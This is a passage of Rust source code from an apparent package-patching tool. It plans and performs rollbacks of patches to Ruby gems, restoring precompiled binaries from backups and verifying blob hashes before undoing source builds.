        if own_matches && installed.is_empty() && !record.ambiguous {
            return None;
        }
        Some(record)
    }

    /// Pass along the CLI's per-hash staging failures. Only the affected
    /// copy needs to report one, and only if it still needs that original.
    pub fn with_original_failures(mut self, failures: &'a HashMap<String, &'static str>) -> Self {
        self.original_failures = Some(failures);
        self
    }

    /// Missing originals that undoing this particular build will read.
    /// Apply can also replace a damaged original in its temporary overlay.
    /// Original files, added inputs and identical shared fixes need no blob.
    pub async fn missing_before_blobs(
        self,
        pkg_path: &Path,
        key: &str,
        files: &HashMap<String, PatchFileInfo>,
        blobs_path: &Path,
        toward: UndoFor,
    ) -> Vec<String> {
        use crate::patch::rollback::{verify_file_rollback, VerifyRollbackStatus};
        let gem = InstalledGem::at(pkg_path).await;
        let Some(copy) = gem
            .copy
            .as_ref()
            .filter(|_| gem.brings_own_build(key, files))
        else {
            return Vec::new();
        };
        let Some(plan) = ruby_build_plan(copy, pkg_path, files, self, toward).await else {
            return Vec::new();
        };
        let mut hashes = Vec::new();
        for (file, entry) in &plan.ruby_files {
            if !crate::patch::apply::is_valid_blob_hash(&entry.before_hash) {
                continue;
            }
            let probe = verify_file_rollback(pkg_path, file, entry, blobs_path).await;
            if probe
                .current_hash
                .as_deref()
                .is_some_and(|hash| hash.eq_ignore_ascii_case(&entry.after_hash))
                && (probe.status == VerifyRollbackStatus::MissingBlob
                    || (toward == UndoFor::Apply
                        && probe.status == VerifyRollbackStatus::Ready
                        && !blob_is_whole(blobs_path, &entry.before_hash).await))
            {
                hashes.push(entry.before_hash.clone());
            }
        }
        hashes
    }

    /// A source build can replace the very file used to identify a platform
    /// distribution. The marker and the original binaries identify it even
    /// after a local edit. Checking the current bytes at undo time prevents
    /// a fallback to the source build from overwriting that edit.
    pub async fn matches_graft(
        self,
        pkg_path: &Path,
        key: &str,
        files: &HashMap<String, PatchFileInfo>,
        verified: &crate::patch::apply::VerifyResult,
    ) -> bool {
        let Some(current) = verified.current_hash.as_deref() else {
            return false;
        };
        let gem = InstalledGem::at(pkg_path).await;
        if !gem.brings_own_build(key, files) {
            return false;
        }
        let scope = gem.scope(self.key, self.files);
        let Some(copy) = gem.copy else {
            return false;
        };
        let rel = normalize_file_path(&verified.file);
        let same_source = self.files.iter().any(|(file, source)| {
            normalize_file_path(file) == rel
                && source.after_hash.eq_ignore_ascii_case(current)
                && files.get(&verified.file).is_some_and(|own| {
                    !own.before_hash.is_empty()
                        && own.before_hash.eq_ignore_ascii_case(&source.before_hash)
                })
        });
        let (rel, ruby, own) = (rel.to_owned(), self.files.clone(), files.clone());
        crate::utils::fs::run_blocking(move || {
            let Some(marker) = read_marker_sync(&copy.gem_dir) else {
                return false;
            };
            if !marker.grafted
                || marker.sources.is_empty()
                || !(marker.lib_artifacts.contains_key(&rel)
                    || (same_source && marker.sources.contains_key(&rel)))
                || scope.precompiled.is_none()
                || scope.builds_extensions
                || !marker.ext_artifacts.is_empty()
                || marker.lib_artifacts.is_empty()
                || !built_for(&marker, &ruby)
            {
                return false;
            }
            graft_replacements(&copy, &marker, &own, None).is_some()
        })
        .await
    }
}

/// Which command undoes the ruby gem's record ([`ruby_build_to_undo`]).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum UndoFor {
    /// The copy's own record is applied next: each binary the undo puts
    /// back must hold content that record knows.
    Apply,
    /// The copy's own record is rolled back next: each binary the undo
    /// puts back must hold that record's original content.
    Rollback,
}

/// What undoing the ruby gem's record does on a precompiled copy
/// ([`ruby_build_to_undo`]).
#[derive(Debug)]
struct RubyBuildUndo {
    /// The files of the ruby gem's record that are undone, as `rollback`
    /// undoes them on the copy ([`rollback_files`]): those the copy's own
    /// record does not list or patches differently.
    ruby_files: HashMap<String, PatchFileInfo>,
    /// The files of the copy's own record (its keys, sorted) that the undo
    /// rewrites: replaced binaries and shared sources with different fixes.
    rewritten: Vec<String>,
}

/// Whether the blob `hash` under `blobs_path` is stored and holds the
/// content its name says.
async fn blob_is_whole(blobs_path: &Path, hash: &str) -> bool {
    crate::patch::apply::is_valid_blob_hash(hash)
        && crate::patch::apply::read_blob_entry(&blobs_path.join(hash))
            .await
            .is_ok_and(|bytes| compute_git_sha256_from_bytes(&bytes).eq_ignore_ascii_case(hash))
}

/// Whether `files` roll back in the copy at `pkg_path` as it stands: a dry
/// run of the rollback passes, and every before blob it reads is stored
/// whole. What is asked before a build is undone for that rollback: the
/// undo drops the build's backup, so a rollback that would fail after it
/// leaves the build alone.
async fn rolls_back_whole(
    scope: crate::utils::repo_root::ReadScope,
    key: &str,
    pkg_path: &Path,
    files: &HashMap<String, PatchFileInfo>,
    blobs_path: &Path,
) -> bool {
    if files.is_empty() {
        return true;
    }
    let would = crate::patch::rollback::rollback_package_patch(
        scope, key, pkg_path, files, blobs_path, true,
    )
    .await;
    if !would.success {
        return false;
    }
    for verified in &would.files_verified {
        let restores = verified.status == crate::patch::rollback::VerifyRollbackStatus::Ready;
        let before = files
            .get(&verified.file)
            .map(|entry| entry.before_hash.as_str())
            .filter(|hash| restores && !hash.is_empty());
        if let Some(hash) = before {
            if !blob_is_whole(blobs_path, hash).await {
                return false;
            }
        }
    }
    true
}

fn graft_still_installed(copy: &GemCopy, marker: &BuildMarker, lib: &str) -> bool {
    marker.grafted
        && is_safe_relative_subpath(lib)
        && marker.lib_artifacts.get(lib).is_some_and(|expected| {
            compute_file_git_sha256_sync(&copy.gem_dir.join(lib))
                .is_ok_and(|actual| actual.eq_ignore_ascii_case(expected))
        })
}

/// A stale graft can only be discarded as a whole. No other backed-up
/// file or absent build input may still need restoring.
fn graft_is_covered(dir: &Path, marker: &BuildMarker) -> bool {
    if !marker.grafted || marker.lib_artifacts.is_empty() || !marker.ext_artifacts.is_empty() {
        return false;
    }
    let backup = dir.join(BACKUP_DIR);
    if refuse_link(&backup, "a backup this tool made").is_err() {
        return false;
    }
    match try_read_backup_info(&backup) {
        Ok(Some(info)) => {
            info.grafted
                && info.absent_files.is_empty()
                && info
                    .lib_files
                    .iter()
                    .all(|path| marker.lib_artifacts.contains_key(path))
        }
        Ok(None) => matches!(try_entry_type(&backup), Ok(None)),
        Err(_) => false,
    }
}

/// Read a graft and whether its marker accounts for the whole backup.
async fn read_graft(dir: &Path) -> Option<(BuildMarker, bool)> {
    let dir = dir.to_owned();
    crate::utils::fs::run_blocking(move || {
        let marker = read_marker_sync(&dir).filter(|m| m.grafted)?;
        let covered = graft_is_covered(&dir, &marker);
        Some((marker, covered))
    })
    .await
}

/// A marker may survive an interrupted cleanup after a successful
/// switch. Ignore it only when every recorded binary has been replaced
/// by known platform content and no source-only edit is left installed.
/// A hand edit, a partial switch or an unreadable file is not evidence
/// of a completed switch.
async fn platform_replaced_source_build(
    dir: &Path,
    marker: &BuildMarker,
    platform: &HashMap<String, PatchFileInfo>,
    source: &HashMap<String, PatchFileInfo>,
) -> bool {
    use crate::patch::file_hash::compute_file_git_sha256;

    for (path, built) in &marker.lib_artifacts {
        if !is_safe_relative_subpath(path) {
            return false;
        }
        let Ok(hash) = compute_file_git_sha256(dir.join(path)).await else {
            return false;
        };
        if hash.eq_ignore_ascii_case(built) || !platform_knows(platform, path, &hash) {
            return false;
        }
    }
    for (file, entry) in source {
        let path = normalize_file_path(file);
        if !is_safe_relative_subpath(path) || entry.is_permissions_only() {
            return false;
        }
        match compute_file_git_sha256(dir.join(path)).await {
            Ok(hash)
                if hash.eq_ignore_ascii_case(&entry.before_hash)
                    || platform_knows(platform, path, &hash) => {}
            Err(e) if crate::patch::apply::is_missing_path(&e) => {}
            _ => return false,
        }
    }
    true
}

fn platform_knows(files: &HashMap<String, PatchFileInfo>, path: &str, hash: &str) -> bool {
    files.iter().any(|(file, entry)| {
        !entry.is_permissions_only()
            && normalize_file_path(file) == path
            && (hash.eq_ignore_ascii_case(&entry.before_hash)
                || hash.eq_ignore_ascii_case(&entry.after_hash))
    })
}

/// A caller can retain the sibling after a successful switch. Check
/// the copy again before blocking a platform operation.
async fn protects_source_build(
    pkg_path: &Path,
    ruby: Option<RubyRecord<'_>>,
    platform: &HashMap<String, PatchFileInfo>,
) -> bool {
    let Some(ruby) = ruby else { return false };
    let Some((marker, covered)) = read_graft(pkg_path).await else {
        return false;
    };
    built_for(&marker, ruby.files)
        && (ruby.ambiguous
            || !covered
            || !platform_replaced_source_build(pkg_path, &marker, platform, ruby.files).await)
}

/// The marker records native inputs only. A source record can also
/// change files that do not participate in the build.
fn built_for(marker: &BuildMarker, files: &HashMap<String, PatchFileInfo>) -> bool {
    marker.grafted
        && !marker.sources.is_empty()
        && marker.sources.iter().all(|(path, hash)| {
            files.iter().any(|(key, entry)| {
                normalize_file_path(key) == path && entry.after_hash.eq_ignore_ascii_case(hash)
            })
        })
}

/// Validate the same backup for selection and undo. Selection can identify
/// a locally edited binary, but only undo may replace it and only while it
/// still holds the recorded build. A rollback must restore original bytes.
fn graft_replacements(
    copy: &GemCopy,
    marker: &BuildMarker,
    files: &HashMap<String, PatchFileInfo>,
    toward: Option<UndoFor>,
) -> Option<Vec<String>> {
    let backup = copy.gem_dir.join(BACKUP_DIR);
    refuse_link(&backup, "a backup this tool made").ok()?;
    let info = read_backup_info(&backup)?;
    if !info.grafted
        || !marker.grafted
        || !marker.ext_artifacts.is_empty()
        || marker.lib_artifacts.is_empty()
        || !marker
            .lib_artifacts
            .keys()
            .all(|lib| info.lib_files.contains(lib))
    {
        return None;
    }
    let mut rewritten = Vec::new();
    for lib in &info.lib_files {
        if !is_safe_relative_subpath(lib)
            || !marker.lib_artifacts.contains_key(lib)
            || (toward.is_some() && !graft_still_installed(copy, marker, lib))
        {
            return None;
        }
        let bytes = read_regular_to_bytes_sync(&backup.join("lib").join(lib)).ok()?;
        let Some((file, entry)) = files
            .iter()
            .find(|(file, entry)| !entry.is_permissions_only() && normalize_file_path(file) == lib)
        else {
            // The copy can ship a second library its own patch leaves alone.
            continue;
        };
        let hash = compute_git_sha256_from_bytes(&bytes);
        if !hash.eq_ignore_ascii_case(&entry.before_hash)
            && (toward == Some(UndoFor::Rollback) || !hash.eq_ignore_ascii_case(&entry.after_hash))
        {
            return None;
        }
        rewritten.push(file.clone());
    }
    Some(rewritten)
}

/// On a precompiled `copy` whose own record is `files`: the undo of the
/// ruby gem's record `ruby`, when the copy holds a build made for that
/// record and undoing it leaves the copy ready for `files`.
///
/// The patch of a platform gem is published after the ruby gem's, so a
/// precompiled copy is first patched through the ruby gem's record: its
/// sources are written, with the build inputs the copy never held, and a
/// build of the source gem takes the place of the prebuilt binary. Once
/// the manifest holds the record of the copy's own platform, that record
/// is the copy's only one and brings the binary the build replaced. What
/// the ruby gem's record did to the copy and the platform record does not
/// take over is then undone: the build inputs it added are removed
/// ([`rollback_files`]), a file it changed that `files` does not list is
/// restored, and the prebuilt binaries come back from the backup
/// ([`restore_backup`]). When both records write the same content, that
/// file stays as it is. A different fix of the same input first restores
/// the original from a verified before blob.
///
/// `None`, and nothing is undone, unless all of this holds:
///
/// - the copy carries a graft's marker and backup, and every source the
///   marker says the build was made from is one `ruby` wrote: the build is
///   that record's, not another's;
/// - each binary in the backup that `files` lists holds content `files`
///   knows (for a rollback, its original content). One `files` does not
///   list goes back as the gem shipped it;
/// - the rest of `ruby` rolls back as the copy stands (a dry run of it
///   passes), and every before blob it reads is stored whole.
///
/// The caller checks the rest of `files` against the copy.
async fn ruby_build_to_undo(
    scope: crate::utils::repo_root::ReadScope,
    copy: &GemCopy,
    pkg_path: &Path,
    files: &HashMap<String, PatchFileInfo>,
    ruby: RubyRecord<'_>,
    blobs_path: &Path,
    toward: UndoFor,
) -> Option<RubyBuildUndo> {
    let plan = ruby_build_plan(copy, pkg_path, files, ruby, toward).await?;
    rolls_back_whole(scope, ruby.key, pkg_path, &plan.ruby_files, blobs_path)
        .await
        .then_some(plan)
}

/// Plan before checking blob availability, so the CLI can fetch just
/// the originals that the undo would need.
async fn ruby_build_plan(
    copy: &GemCopy,
    pkg_path: &Path,
    files: &HashMap<String, PatchFileInfo>,
    ruby: RubyRecord<'_>,
    toward: UndoFor,
) -> Option<RubyBuildUndo> {
    if ruby.ambiguous {
        return None;
    }
    let (c, own, ruby_wrote) = (copy.clone(), files.clone(), ruby.files.clone());
    let mut rewritten = crate::utils::fs::run_blocking(move || {
        let marker = read_marker_sync(&c.gem_dir)?;
        if !built_for(&marker, &ruby_wrote) {
            return None;
        }
        graft_replacements(&c, &marker, &own, Some(toward))
    })
    .await?;
    let mut ruby_files = rollback_files(pkg_path, ruby.key, ruby.files).await;
    ruby_files.retain(|key, source| {
        let Some((file, own)) = files.iter().find(|(file, entry)| {
            !entry.is_permissions_only() && normalize_file_path(file) == normalize_file_path(key)
        }) else {
            return true;
        };
        // A different fix of the same source needs its original back.
        if !source.before_hash.is_empty()
            && source.before_hash.eq_ignore_ascii_case(&own.before_hash)
            && !source.after_hash.eq_ignore_ascii_case(&own.after_hash)
        {
            rewritten.push(file.clone());
            return true;
        }
        false
    });
    rewritten.sort();
    Some(RubyBuildUndo {
        ruby_files,
        rewritten,
    })
}

impl RubyBuildUndo {
    /// Undo what is left of the ruby gem's record `ruby_key` on `copy`,
    /// then put the prebuilt binaries back and drop the build's marker and
    /// backup. The
    /// error says what to run when that stops partway.
    async fn run(
        &self,
        scope: crate::utils::repo_root::ReadScope,
        copy: &GemCopy,
        pkg_path: &Path,
        ruby_key: &str,
        blobs_path: &Path,
    ) -> Result<(), String> {
        let failed = |why: String| {
            let name = gem_name_of(&copy.full_name);
            format!(
                "the copy holds a build made for the ruby gem's patch ({ruby_key}), and what \
                 that patch wrote could not be undone ({why}); part of it may be undone. Run \
                 `bundle pristine {name}` (or `gem pristine {name}`) to reinstall the gem as \
                 it shipped"
            )
        };
        if !self.ruby_files.is_empty() {
            let rolled = crate::patch::rollback::rollback_package_patch(
                scope,
                ruby_key,
                pkg_path,
                &self.ruby_files,
                blobs_path,
                false,
            )
            .await;
            if !rolled.success {
                return Err(failed(rolled.error.unwrap_or_default()));
            }
        }
        let c = copy.clone();
        crate::utils::fs::run_blocking(move || {
            restore_backup(&c, read_marker_sync(&c.gem_dir).as_ref())
        })
        .await
        .map_err(|e| failed(e.to_string()))
    }
}

/// Whether the file at `path` holds content the record entry knows, its
/// original or its patched content. `None` when there is no file.
fn holds_known_content(path: &Path, entry: &PatchFileInfo) -> std::io::Result<Option<bool>> {
    let bytes = match read_regular_to_bytes_sync(path) {
        Ok(bytes) => bytes,
        Err(e) if crate::patch::apply::is_missing_path(&e) => return Ok(None),
        Err(e) => return Err(e),
    };
    let hash = compute_git_sha256_from_bytes(&bytes);
    Ok(Some(
        hash.eq_ignore_ascii_case(&entry.before_hash)
            || hash.eq_ignore_ascii_case(&entry.after_hash),
    ))
}

/// The files of the record `files` (its keys, sorted) that a graft's
/// backup in `copy` would put right: each holds neither content of the
/// record, and the backup restores it to content the record knows. That
/// is a binary a build of the source gem replaced after the record's own
/// was written ([`OwnBuildApply::apply`]).
///
/// Empty when the copy has no backup, when the backup is not a graft's,
/// when it holds a file that is not the record's or content the record
/// does not know (putting it back writes every file it holds), and when
/// it lists files the patch added to the copy (`absent_files`): `rollback`
/// reads that list from the backup, which putting the build back removes.
async fn replaced_binaries(
    copy: &GemCopy,
    files: &HashMap<String, PatchFileInfo>,
) -> std::io::Result<Vec<String>> {
    let (copy, files) = (copy.clone(), files.clone());
    crate::utils::fs::run_blocking(move || {
        let backup = copy.gem_dir.join(BACKUP_DIR);
        refuse_link(&backup, "a backup this tool made")?;
        if try_entry_type(&backup.join(BACKUP_INFO))?.is_none() {
            return Ok(Vec::new());
        }
        let info: BackupInfo =
            serde_json::from_slice(&read_regular_to_bytes_sync(&backup.join(BACKUP_INFO))?)
                .map_err(std::io::Error::other)?;
        if !info.grafted || !info.absent_files.is_empty() {
            return Ok(Vec::new());
        }
        // Putting the backup back writes every file it lists
        // ([`restore_backup`]): each must be a file of the record, and
        // hold content the record knows.
        let marker = read_marker_sync(&copy.gem_dir);
        if marker.as_ref().is_some_and(|marker| {
            marker
                .sources
                .keys()
                .any(|path| !files.keys().any(|key| normalize_file_path(key) == path))
        }) {
            return Ok(Vec::new());
        }
        let mut replaced = Vec::new();
        for lib in &info.lib_files {
            let listed = files.iter().find(|(file, entry)| {
                !entry.is_permissions_only() && normalize_file_path(file) == lib
            });
            let Some((file, entry)) = listed.filter(|_| is_safe_relative_subpath(lib)) else {
                return Ok(Vec::new());
            };
            if holds_known_content(&backup.join("lib").join(lib), entry)? != Some(true) {
                return Ok(Vec::new());
            }
            if holds_known_content(&copy.gem_dir.join(lib), entry)? == Some(false) {
                if !marker
                    .as_ref()
                    .is_some_and(|m| graft_still_installed(&copy, m, lib))
                {
                    return Ok(Vec::new());
                }
                replaced.push(file.clone());
            }
        }
        replaced.sort();
        Ok(replaced)
    })
    .await
}

/// After the record `files` was applied whole to `copy`: drop what an
/// earlier graft left there and the record now makes stale, so the copy
/// carries no marker and no backup, as a copy the record was first applied
/// to carries none. A later `rollback` would otherwise restore that backup
/// over the record's own files, or refuse a marker with no backup.
///
/// Only a graft's leftovers go, and only when every file they name is one
/// the record wrote: a backup with any other file, or one that lists files
/// the patch added (`absent_files`), is kept.
fn drop_graft_leftovers(copy: &GemCopy, files: &HashMap<String, PatchFileInfo>) {
    let written = |rel: &String| {
        files
            .iter()
            .any(|(key, entry)| !entry.is_permissions_only() && normalize_file_path(key) == rel)
    };
    let backup = copy.gem_dir.join(BACKUP_DIR);
    let info = refuse_link(&backup, "a backup this tool made")
        .ok()
        .and_then(|()| read_regular_to_bytes_sync(&backup.join(BACKUP_INFO)).ok())
        .and_then(|bytes| serde_json::from_slice::<BackupInfo>(&bytes).ok());
    let stale_backup = info.as_ref().is_some_and(|info| {
        info.grafted && info.absent_files.is_empty() && info.lib_files.iter().all(written)
    });
    let no_backup = matches!(std::fs::symlink_metadata(&backup), Err(e) if crate::patch::apply::is_missing_path(&e));
    if !stale_backup && !no_backup {
        return;
    }
    let stale_marker = read_marker_sync(&copy.gem_dir)
        .is_some_and(|marker| marker.grafted && marker.lib_artifacts.keys().all(written));
    if stale_backup {
        // No marker file at all. One that is there and cannot be read
        // keeps its backup: `rollback` needs the pair.
        let unmarked = matches!(try_entry_type(&copy.gem_dir.join(MARKER_FILE)), Ok(None));
        if stale_marker || unmarked {
            let _ = remove_dir_if_exists(&backup);
        }
    }
    if stale_marker {
        let _ = std::fs::remove_file(copy.gem_dir.join(MARKER_FILE));
    }
}

/// What `rollback` asks before it reads the gem copy at `pkg_path` for the
/// record `key` (a manifest purl): the files of the record that hold a
/// build an earlier release made over the record's own binary, and that
/// the backup of that run puts back ([`replaced_binaries`]). Empty for a
/// record that does not bring the copy its compiled code
/// ([`brings_own_build`]), unless every other file of the record
/// holds its original or its patched content, and unless every before
/// blob under `blobs_path` the rollback then reads is stored and holds the
/// content the record names: `rollback` restores no other copy, and
/// putting the build back drops its backup, so a rollback that would fail
/// after it leaves its build alone.
pub async fn replaced_build_files(
    pkg_path: &Path,
    key: &str,
    files: &HashMap<String, PatchFileInfo>,
    blobs_path: &Path,
) -> Vec<String> {
    let gem = InstalledGem::at(pkg_path).await;
    if !gem.brings_own_build(key, files) {
        return Vec::new();
    }
    let Some(copy) = gem.copy else {
        return Vec::new();
    };
    let replaced = replaced_binaries(&copy, files).await.unwrap_or_default();
    if replaced.is_empty() {
        return replaced;
    }
    let (gem_dir, rest) = (copy.gem_dir.clone(), files.clone());
    let skip = replaced.clone();
    // The before blob of each file the rollback restores once the build
    // is back: `None` when a file other than the replaced ones holds
    // content the record does not know.
    let to_read = crate::utils::fs::run_blocking(move || {
        let mut to_read = Vec::new();
        for (key, entry) in &rest {
            if entry.is_permissions_only() || entry.before_hash.is_empty() {
                // A file the record adds is deleted, or may be gone already.
                if !skip.contains(key) && !entry.is_permissions_only() {
                    let rel = normalize_file_path(key);
                    match holds_known_content(&gem_dir.join(rel), entry) {
                        Ok(Some(true) | None) => {}
                        _ => return None,
                    }
                }
                continue;
            }
            let rel = normalize_file_path(key);
            // A replaced binary holds what the backup puts back.
            let path = if skip.contains(key) {
                gem_dir.join(BACKUP_DIR).join("lib").join(rel)
            } else {
                gem_dir.join(rel)
            };
            let bytes = match read_regular_to_bytes_sync(&path) {
                Ok(bytes) => bytes,
                Err(_) => return None,
            };
            let hash = compute_git_sha256_from_bytes(&bytes);
            if hash.eq_ignore_ascii_case(&entry.before_hash) {
                continue;
            }
            if !hash.eq_ignore_ascii_case(&entry.after_hash) {
                return None;
            }
            to_read.push(entry.before_hash.clone());
        }
        Some(to_read)
    })
    .await;
    let Some(to_read) = to_read else {
        return Vec::new();
    };
    for hash in &to_read {
        let whole = crate::patch::apply::is_valid_blob_hash(hash)
            && crate::patch::apply::read_blob_entry(&blobs_path.join(hash))
                .await
                .is_ok_and(|bytes| {
                    compute_git_sha256_from_bytes(&bytes).eq_ignore_ascii_case(hash)
                });
        if !whole {
            return Vec::new();
        }
    }
    replaced
}

/// Put back the binaries [`replaced_build_files`] names for the gem copy
/// at `pkg_path`, from the backup of the run that replaced them, and drop
/// that run's marker and backup ([`restore_backup`]). `Ok(false)` when
/// there is nothing to put back. What `rollback` runs first: with those
/// binaries back, every file of the record holds content the record
/// knows, and the files can be restored from the blobs under `blobs_path`.
pub async fn put_back_replaced_build(
    pkg_path: &Path,
    key: &str,
    files: &HashMap<String, PatchFileInfo>,
    blobs_path: &Path,
) -> Result<bool, String> {
    restore_replaced_files(pkg_path, key, files, blobs_path)
        .await
        .map(|restored| !restored.is_empty())
}

/// Keep the names for rollback's report even when the backup itself
/// restored the original binaries and no before blob had to be written.
async fn restore_replaced_files(
    pkg_path: &Path,
    key: &str,
    files: &HashMap<String, PatchFileInfo>,
    blobs_path: &Path,
) -> Result<Vec<String>, String> {
    let restored = replaced_build_files(pkg_path, key, files, blobs_path).await;
    if restored.is_empty() {
        return Ok(restored);
    }
    let Some(copy) = GemCopy::of(pkg_path) else {
        return Ok(Vec::new());
    };
    let gem_name = gem_name_of(&copy.full_name).to_string();
    crate::utils::fs::run_blocking(move || {
        restore_backup(&copy, read_marker_sync(&copy.gem_dir).as_ref())
    })
    .await
    .map(|()| restored)
    .map_err(|e| {
        format!(
            "an earlier socket-patch built over a binary this patch brings, and what that \
             build replaced could not be put back ({e}); run `gem pristine {gem_name}` to \
             reinstall the gem as it shipped"
        )
    })
}

/// Roll the record `key` (a manifest purl) with `files` back in the gem
/// copy at `pkg_path`, from the before blobs under `blobs_path`: the
/// restore of the files `rollback` runs for a gem, before it restores a
/// build `apply` made ([`restore_original_build`]).
///
/// First, a build an earlier release made over a binary the record itself
/// brings is put back ([`put_back_replaced_build`]): with it there, that
/// file holds neither content and nothing could be restored. A dry run
/// puts nothing back. It reads the copy without those files, and reports
/// each as a file the run restores: the run writes it from that build's
/// backup, whatever the rest of the copy holds. A copy this does not put
/// right is read as it is, and fails with what to run.
///
/// A build made for the ruby gem's record `ruby_record` of the same
/// version is undone first as well, with what else that record wrote into
/// the copy ([`ruby_build_to_undo`]), when this record then rolls back.
///
/// A build input `apply` added to a gem copy that did not hold it is
/// removed, not restored ([`rollback_files`]).
pub async fn rollback_gem_patch(
    scope: crate::utils::repo_root::ReadScope,
    key: &str,
    pkg_path: &Path,
    files: &HashMap<String, PatchFileInfo>,
    blobs_path: &Path,
    dry_run: bool,
    ruby_record: Option<RubyRecord<'_>>,
) -> crate::patch::rollback::RollbackResult {
    // Read before a build is undone: the backup that goes with it lists
    // the build inputs `apply` added, which are removed, not restored.
    let mut gem_files = rollback_files(pkg_path, key, files).await;
    let mut put_back_failed = None;
    let mut restored_first = Vec::new();
    let mut restored_by =
        "a build of an earlier socket-patch is replaced by the binary it replaced";
    // A build made for the ruby gem's record is undone with what else that
    // record wrote, when the rest of this record then rolls back.
    let mut ruby_undo = None;
    let mut own_build = false;
    let mut undone = Vec::new();
    if let Some(ruby) = ruby_record {
        let gem = InstalledGem::at(pkg_path).await;
        if let Some(copy) = gem
            .copy
            .as_ref()
            .filter(|_| gem.brings_own_build(key, files))
        {
            own_build = true;
            let undo = ruby_build_to_undo(
                scope,
                copy,
                pkg_path,
                files,
                ruby,
                blobs_path,
                UndoFor::Rollback,
            )
            .await;
            if let Some(undo) = undo {
                let mut rest = gem_files.clone();
                rest.retain(|file, _| !undo.rewritten.contains(file));
                if rolls_back_whole(scope, key, pkg_path, &rest, blobs_path).await {
                    ruby_undo = Some((undo, copy.clone(), ruby.key));
                }
            }
        }
    }
    if let Some((undo, copy, ruby_key)) = ruby_undo {
        if dry_run {
            restored_first = undo.rewritten;
            restored_by = "the build made for the ruby gem's patch is undone first";
        } else {
            match undo.run(scope, &copy, pkg_path, ruby_key, blobs_path).await {
                Ok(()) => undone = undo.rewritten,
                Err(why) => put_back_failed = Some(why),
            }
        }
    } else if own_build && protects_source_build(pkg_path, ruby_record, files).await {
        return protected_ruby_build(key, pkg_path);
    } else if dry_run {
        restored_first = replaced_build_files(pkg_path, key, files, blobs_path).await;
    } else {
        match restore_replaced_files(pkg_path, key, files, blobs_path).await {
            Ok(restored) => undone = restored,
            Err(why) => put_back_failed = Some(why),
        }
    }
    gem_files.retain(|file, _| !restored_first.contains(file));
    let mut result = crate::patch::rollback::rollback_package_patch(
        scope, key, pkg_path, &gem_files, blobs_path, dry_run,
    )
    .await;
    // The binaries the undo put back are files this run restored.
    if result.success {
        for file in undone {
            if !result.files_rolled_back.contains(&file) {
                result.files_rolled_back.push(file);
            }
        }
    }
    // A put-back that failed partway is the cause, whatever the files then
    // showed.
    if let Some(why) = put_back_failed {
        result.success = false;
        result.error = Some(format!("{RESTORE_FAILED_CODE}: {why}"));
    }
    // A completed switch can leave its old marker and backup behind.
    // Once the platform rollback has put every original binary back,
    // do not let restore_original_build overwrite it with a stale backup.
    if result.success && !dry_run && !is_ruby_platform_record(key) {
        if let Some(copy) = GemCopy::of(pkg_path) {
            let files = files.clone();
            crate::utils::fs::run_blocking(move || {
                let Some(marker) = read_marker_sync(&copy.gem_dir) else {
                    return;
                };
                if graft_is_covered(&copy.gem_dir, &marker)
                    && marker.lib_artifacts.iter().all(|(rel, built)| {
                        if !is_safe_relative_subpath(rel) {
                            return false;
                        }
                        let Ok(hash) = compute_file_git_sha256_sync(&copy.gem_dir.join(rel)) else {
                            return false;
                        };
                        !hash.eq_ignore_ascii_case(built)
                            && files.iter().any(|(path, entry)| {
                                !entry.is_permissions_only()
                                    && normalize_file_path(path) == rel
                                    && hash.eq_ignore_ascii_case(&entry.before_hash)
                            })
                    })
                {
                    drop_graft_leftovers(&copy, &files);
                }
            })
            .await;
        }
    }
    if dry_run && result.success {
        use crate::patch::rollback::{VerifyRollbackResult, VerifyRollbackStatus};
        result
            .files_verified
            .extend(restored_first.iter().map(|file| VerifyRollbackResult {
                file: file.clone(),
                status: VerifyRollbackStatus::Ready,
                message: Some(restored_by.to_string()),
                current_hash: None,
                expected_hash: None,
                target_hash: Some(files[file].before_hash.clone()),
            }));
    }
    result
}

/// A platform-only rollback must leave a source build intact. The same
/// holds when both records were selected but the undo checks failed.
pub fn protected_ruby_build(key: &str, pkg_path: &Path) -> crate::patch::rollback::RollbackResult {
    crate::patch::rollback::RollbackResult {
        package_key: key.to_owned(),
        package_path: pkg_path.display().to_string(),
        success: false,
        files_verified: Vec::new(),
        files_rolled_back: Vec::new(),
        error: Some("The source patch's build was kept. Roll back both gem records together with their original blobs available. Save any local changes before reinstalling the gem.".to_owned()),
        sidecar: None,
    }
}

/// Put the backed-up original build back over socket-patch's build, then
/// drop the marker and the backup. For a gem RubyGems built, the extension
/// dir the backup names must be this gem's under the home
/// ([`confined_ext_dir`]) and no symlink, or nothing is touched. For a
/// precompiled copy the backup holds its prebuilt binaries, which go back
/// where they were under the gem dir, bytes and mode.
fn restore_backup(copy: &GemCopy, marker: Option<&BuildMarker>) -> std::io::Result<()> {
    let backup = copy.gem_dir.join(BACKUP_DIR);
    let info: BackupInfo =
        serde_json::from_slice(&read_regular_to_bytes_sync(&backup.join(BACKUP_INFO))?)
            .map_err(std::io::Error::other)?;
    let restore_lib_files = || -> std::io::Result<()> {
        for lib in &info.lib_files {
            if !is_safe_relative_subpath(lib) {
                continue;
            }
            let saved = backup.join("lib").join(lib);
            let bytes = read_regular_to_bytes_sync(&saved)?;
            let perms = std::fs::symlink_metadata(&saved)?.permissions();
            // With the mode the backup kept.
            replace_file(&copy.gem_dir.join(lib), |stage| {
                std::fs::write(stage, &bytes)?;
                std::fs::set_permissions(stage, perms)
            })?;
        }
        Ok(())
    };
    if info.grafted {
        restore_lib_files()?;
    } else {
        let ext_dir = confined_ext_dir(copy, &info.extension_dir).ok_or_else(|| {
            std::io::Error::new(
                std::io::ErrorKind::InvalidData,
                format!(
                    "the backup names {:?}, which is not this gem's extension dir under {}",
                    info.extension_dir,
                    copy.home.display()
                ),
            )
        })?;
        // It is emptied and refilled by path.
        refuse_link(&ext_dir, "this gem's extension dir")?;
        // socket-patch's lib copies go; the originals come back.
        for lib in marker.iter().flat_map(|m| m.lib_artifacts.keys()) {
            if is_safe_relative_subpath(lib) && !info.lib_files.contains(lib) {
                let _ = std::fs::remove_file(copy.gem_dir.join(lib));
            }
        }
        // So does what an in-place build added to the gem's own tree.
        for created in &info.created_files {
            if is_safe_relative_subpath(created) && !is_own_entry(created) {
                let _ = std::fs::remove_file(copy.gem_dir.join(created));
            }
        }
        remove_dir_if_exists(&ext_dir)?;
        if info.had_extension_dir {
            copy_tree_sync(&backup.join("ext"), &ext_dir)?;
        }
        restore_lib_files()?;
    }
    match std::fs::remove_file(copy.gem_dir.join(MARKER_FILE)) {
        Err(e) if e.kind() != std::io::ErrorKind::NotFound => return Err(e),
        _ => {}
    }
